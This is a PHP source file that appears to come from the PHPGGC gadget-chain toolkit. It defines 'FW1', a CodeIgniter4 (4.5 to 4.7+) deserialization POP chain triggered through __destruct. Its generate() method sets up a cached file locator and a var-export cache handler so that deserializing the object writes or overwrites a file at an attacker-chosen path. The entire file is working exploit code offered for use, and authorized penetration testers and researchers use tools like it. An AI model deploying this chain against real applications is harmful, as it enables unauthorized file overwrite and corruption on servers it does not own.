<?php

namespace GadgetChain\CodeIgniter4;

class FW1 extends \PHPGGC\GadgetChain\FileWrite
{
    public static $version = '4.5 <= 4.7+';
    public static $vector = '__destruct';
    public static $author = 'reverseth';
    public static $information = 'Actually, this POP chain writes (or replaces the content of) the choosen file with the following content : "<?php return array (0 => \'\',);" It is also possible to choose a string to write inside the array ("<?php return array (0 => \'<here>\',);"), but I did not find a way to execute it.';

    public function generate(array $parameters)
    {
        $obj = new \CodeIgniter\Autoloader\FileLocatorCached(basename($parameters['remote_path']));
        $obj->cache = [$parameters['data']];
        $obj->cacheHandler = new \CodeIgniter\Cache\FactoriesCache\FileVarExportHandler();
        $obj->cacheHandler->path = dirname($parameters['remote_path']);
        return $obj;
    }
}